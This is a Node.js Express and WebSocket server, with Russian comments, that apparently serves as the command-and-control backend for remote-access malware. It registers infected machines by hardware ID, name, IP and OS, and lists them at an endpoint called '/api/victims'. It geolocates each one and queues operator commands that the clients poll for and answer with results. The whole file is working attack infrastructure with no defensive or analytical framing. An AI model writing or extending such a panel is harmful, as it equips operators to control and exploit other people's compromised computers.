const express = require('express');
const http = require('http');
const WebSocket = require('ws');

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server });

app.use(express.static(__dirname));
app.use(express.json({ limit: '50mb' }));

let clients = [];
let commands = []; // очередь команд { hwid, cmd, payload, result, ts }

async function lookupCountry(ip) {
    if (!ip || ip === '0.0.0.0' || ip.startsWith('127.') ||
        ip.startsWith('192.168.') || ip.startsWith('10.') ||
        ip.startsWith('172.')) {
        return { country: 'Local', code: '' };
    }
    try {
        const r = await fetch(`https://ipwho.is/${encodeURIComponent(ip)}`);
        if (!r.ok) return { country: 'N/A', code: '' };
        const j = await r.json();
        if (j.success === false) return { country: 'N/A', code: '' };
        return { country: j.country || 'N/A', code: (j.country_code || '').toLowerCase() };
    } catch {
        return { country: 'N/A', code: '' };
    }
}

app.post('/api/register', async (req, res) => {
    const b = req.body || {};
    const hwid = b.hwid || b.uid;
    if (!hwid) return res.status(400).json({ error: 'hwid required' });

    const existing = clients.find(c => c.hwid === hwid);
    if (existing) {
        existing.pcName = b.pcName || existing.pcName;
        existing.ip = b.ip || existing.ip;
        existing.publicIp = b.publicIp || existing.publicIp;
        existing.os = b.os || existing.os;
        existing.lastSeen = Date.now();
        existing.status = 'online';
    } else {
        const geo = await lookupCountry(b.publicIp || b.ip);
        clients.push({
            hwid,
            pcName: b.pcName || 'Unknown',
            ip: b.ip || '0.0.0.0',
            publicIp: b.publicIp || '',
            os: b.os || 'N/A',
            country: geo.country,
            countryCode: geo.code,
            status: 'online',
            lastSeen: Date.now()
        });
    }
    res.json({ ok: true });
});

app.get('/api/victims', (req, res) => {
    res.json(clients.map(c => ({
        hwid: c.hwid,
        pcName: c.pcName,
        ip: c.ip,
        publicIp: c.publicIp,
        os: c.os,
        country: c.country,
        countryCode: c.countryCode,
        status: c.status || 'online'
    })));
});

// Отправить команду клиенту
app.post('/api/command', (req, res) => {
    const { hwid, cmd, payload } = req.body || {};
    if (!hwid || !cmd) return res.status(400).json({ error: 'hwid and cmd required' });
    const c = clients.find(x => x.hwid === hwid);
    if (!c) return res.status(404).json({ error: 'client not found' });

    commands.push({ hwid, cmd, payload: payload || '', ts: Date.now() });
    res.json({ ok: true });
});

// Получить результат команды
app.get('/api/command/:hwid/:cmd', (req, res) => {
    const { hwid, cmd } = req.params;
    const result = commands.filter(c => c.hwid === hwid && c.cmd === cmd && c.result);
    res.json(result.map(r => ({ cmd: r.cmd, result: r.result, ts: r.ts })));
});

// Клиент забирает очередь
app.get('/api/poll/:hwid', (req, res) => {
    const { hwid } = req.params;
    const list = commands.filter(c => c.hwid === hwid && !c.result);
    res.json(list.map(({ cmd, payload }) => ({ cmd, payload })));
});

// Клиент присылает результат
app.post('/api/result', (req, res) => {
    const { hwid, cmd, result } = req.body || {};
    if (!hwid || !cmd) return res.status(400).json({ error: 'hwid and cmd required' });
    const cmdObj = commands.find(c => c.hwid === hwid && c.cmd === cmd && !c.result);
    if (cmdObj) cmdObj.result = result;
    else commands.push({ hwid, cmd, result, ts: Date.now() });
    res.json({ ok: true });
});

setInterval(() => {
    const now = Date.now();
    clients.forEach(c => {
        if (now - (c.lastSeen || 0) > 60000) c.status = 'offline';
    });
}, 10000);

wss.on('connection', (ws) => {
    ws.on('message', (message) => {
        try {
            const data = JSON.parse(message);
            if (data.type === 'register') {
                const uid = data.uid || data.hwid;
                const existing = clients.find(c => c.hwid === uid);
                if (existing) {
                    existing.socket = ws;
                    existing.status = 'online';
                    existing.lastSeen = Date.now();
                } else {
                    clients.push({
                        hwid: uid,
                        pcName: data.pcName || 'Unknown',
                        ip: data.ip || '0.0.0.0',
                        publicIp: '',
                        os: data.os || 'N/A',
                        country: 'N/A',
                        countryCode: '',
                        status: 'online',
                        lastSeen: Date.now(),
                        socket: ws
                    });
                }
            }
        } catch (e) { console.error('WS parse error:', e); }
    });
    ws.on('close', () => { clients = clients.filter(c => c.socket !== ws); });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => console.log(`Сервер запущен на порту ${PORT}`));
